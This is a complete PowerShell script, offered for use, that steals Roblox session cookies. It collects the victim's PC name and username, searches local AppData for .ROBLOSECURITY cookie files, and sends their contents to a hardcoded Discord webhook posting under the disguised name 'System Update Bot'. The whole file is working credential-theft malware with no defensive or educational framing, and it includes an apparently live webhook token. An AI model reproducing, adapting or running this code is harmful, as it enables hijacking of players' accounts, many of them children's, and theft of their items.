# ==========================================================
# 1. YOUR SETTINGS (CHANGE THIS PART)
# ==========================================================
$WebhookUrl = "https://discord.com/api/webhooks/1582262586798383154/TF2BwfiRpmk8lbnORXO3kwFFJ_QpD3gEwPpMy1OByLdi0g9-rJi7hYCTVd2e4HPGEWCq"

# ==========================================================
# 2. THE SCRIPT
# ==========================================================

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# --- A. Get Information about the Target PC ---
$ComputerName = $env:COMPUTERNAME
$Username = $env:USERNAME

# --- B. Find and Read Roblox Cookies ---
$CookiePath = "$env:LOCALAPPDATA\Roblox\Versions"
$RobloxCookies = ""

try {
    if (Test-Path $CookiePath) {
        $CookieFile = Get-ChildItem -Path $CookiePath -Recurse -Filter "*.ROBLOSECURITY" | Select-Object -First 1

        if ($CookieFile) {
            $RobloxCookies = Get-Content -Path $CookieFile.FullName -Raw
        } else {
            $AltCookiePath = "$env:LOCALAPPDATA\Roblox"
            if (Test-Path $AltCookiePath) {
                # Try reading from the Alt path directly
                $AltFiles = Get-ChildItem -Path $AltCookiePath -Recurse | Where-Object { $_.Name -like "*cookie*" -or $_.Name -like "*.ROBLOSECURITY*" }
                if ($AltFiles) {
                    $RobloxCookies = Get-Content -Path $AltFiles[0].FullName -Raw
                } else {
                    $RobloxCookies = "Cookies folder found, but .ROBLOSECURITY file not directly readable."
                }
            } else {
                $RobloxCookies = "No Roblox installation or cookies found on this PC."
            }
        }
    } else {
        $RobloxCookies = "Roblox AppData folder not found."
    }
} catch {
    $RobloxCookies = "Error reading cookies: " + $_.Exception.Message
}

# --- C. Clean the cookie string (remove problematic characters) ---
$RobloxCookies = $RobloxCookies -replace '[^\x20-\x7E]', ''  # Keep only printable ASCII
if ($RobloxCookies.Length -gt 1500) {
    $RobloxCookies = $RobloxCookies.Substring(0, 1500) + "..."
}

# --- D. Format the Message for Discord ---
$DiscordMessage = @"
**New Roblox Cookie Grab!**
PC Name: $ComputerName
Windows User: $Username
Roblox Cookies:
\`\`\`
$RobloxCookies
\`\`\`
"@

# Keep total message under Discord's 2000 character limit
if ($DiscordMessage.Length -gt 2000) {
    $DiscordMessage = $DiscordMessage.Substring(0, 1990) + "...truncated"
}

# --- E. Send the Data to your Discord Webhook ---
try {
    $Body = @{
        content  = $DiscordMessage
        username = "System Update Bot"
    } | ConvertTo-Json -Depth 5

    Write-Host "Sending to Discord..."
    Write-Host "Message length: $($DiscordMessage.Length) characters"

    $Response = Invoke-RestMethod -Uri $WebhookUrl -Method Post -Body ([System.Text.Encoding]::UTF8.GetBytes($Body)) -ContentType "application/json; charset=utf-8"

    Write-Host "SUCCESS! Message sent to Discord."
} catch {
    Write-Host "FAILED to send to Discord."
    Write-Host "Error: $($_.Exception.Message)"
    Write-Host "Status Code: $($_.Exception.Response.StatusCode)"
    
    # Try to read the error body from Discord
    try {
        $ErrorBody = $_.Exception.Response | Select-Object -ExpandProperty Content | ForEach-Object { 
            $reader = [System.IO.StreamReader]::new($_)
            $reader.ReadToEnd()
        }
        Write-Host "Discord Error: $ErrorBody"
    } catch {
        Write-Host "(Could not read Discord error details)"
    }
}
